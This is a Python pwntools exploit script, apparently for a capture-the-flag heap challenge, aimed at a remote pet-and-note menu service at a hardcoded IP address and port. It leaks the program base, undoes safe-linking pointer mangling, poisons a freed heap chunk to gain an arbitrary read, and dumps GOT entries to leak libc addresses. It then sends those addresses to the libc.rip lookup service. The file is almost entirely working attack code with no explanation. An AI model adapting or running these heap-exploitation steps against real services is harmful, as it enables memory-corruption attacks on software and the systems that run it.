#!/usr/bin/env python3
import json
import requests
from pwn import *

context.log_level = 'info'
HOST, PORT = '169.58.126.107', 5007
MASK = (1 << 64) - 1


def rol(x, n):
    return ((x << n) | (x >> (64 - n))) & MASK


def ror(x, n):
    return ((x >> n) | (x << (64 - n))) & MASK


class WV:
    def __init__(self):
        self.io = remote(HOST, PORT)
        self.io.recvuntil(b'> ')

    def add_pet(self, idx, kind, name):
        io = self.io
        io.sendline(b'1')
        io.recvuntil(b'Index (0-15): ')
        io.sendline(str(idx).encode())
        io.recvuntil(b'Kind (0=cat, 1=dog): ')
        io.sendline(str(kind).encode())
        io.recvuntil(b'Name: ')
        io.sendline(name)
        io.recvuntil(b'> ')

    def remove_pet(self, idx):
        io = self.io
        io.sendline(b'2')
        io.recvuntil(b'Index: ')
        io.sendline(str(idx).encode())
        io.recvuntil(b'> ')

    def leak_qword(self, idx):
        io = self.io
        io.sendline(b'9')
        io.recvuntil(b'Index: ')
        io.sendline(str(idx).encode())
        line = io.recvline()
        io.recvuntil(b'> ')
        return int(line.strip(), 16)

    def poke(self, idx, payload):
        assert len(payload) == 0x20
        io = self.io
        io.sendline(b'3')
        io.recvuntil(b'Index: ')
        io.sendline(str(idx).encode())
        io.recvuntil(b'Bytes (up to 32): ')
        io.send(payload)
        io.recvuntil(b'> ')

    def add_note(self, idx, size, content):
        io = self.io
        io.sendline(b'5')
        io.recvuntil(b'Index (0-15): ')
        io.sendline(str(idx).encode())
        io.recvuntil(b'Size: ')
        io.sendline(str(size).encode())
        io.recvuntil(b'Content: ')
        io.send(content)
        io.recvuntil(b'> ')

    def peek_note(self, idx, nbytes=0x20):
        io = self.io
        io.sendline(b'7')
        io.recvuntil(b'Index: ')
        io.sendline(str(idx).encode())
        io.recvuntil(b'Note: ')
        data = io.recvn(nbytes)
        io.recvline()
        io.recvuntil(b'> ')
        return data

    def close(self):
        self.io.close()


def one_run():
    w = WV()
    w.add_pet(0, 0, b'AAAA')
    w.add_pet(1, 0, b'BBBB')
    base = w.leak_qword(1) - 0x4cb0
    log.info('PIE base: %#x', base)

    w.remove_pet(0)
    leak = w.leak_qword(0)
    pet0 = ror(leak, 7)
    log.info('pet0 = %#x (check %#x)', pet0, rol(pet0, 7))
    assert rol(pet0, 7) == leak

    T = base + 0x5128  # &notes[1]
    w.poke(0, p64(T ^ rol(pet0, 7)) + b'\x00' * 24)
    w.add_note(0, 0x20, b'A')
    target = base + 0x4f68  # GOT printf
    w.add_note(1, 0x20, p64(target) + b'\x00' * 24)
    data = w.peek_note(1, 0x20)
    vals = [u64(data[i:i + 8]) for i in range(0, 0x20, 8)]
    log.info('GOT @ %#x: %s', target, [hex(v) for v in vals])
    w.close()
    return base, vals


base, vals = one_run()
printf_addr, write_addr, strchr_addr, strncpy_addr = vals
if not (printf_addr >> 40 == 0x7f and write_addr >> 40 == 0x7f):
    log.failure('GOT leak does not look like libc; retrying once')
    base, vals = one_run()
    printf_addr, write_addr, strchr_addr, strncpy_addr = vals

log.success('printf=%#x write=%#x strchr=%#x strncpy=%#x',
            printf_addr, write_addr, strchr_addr, strncpy_addr)

q = {"symbols": {"printf": hex(printf_addr), "write": hex(write_addr)}}
r = requests.post("https://libc.rip/api/find", json=q, timeout=60)
print("HTTP", r.status_code)
try:
    js = r.json()
    print(json.dumps(js, indent=2)[:6000])
except Exception:
    print(r.text[:2000])
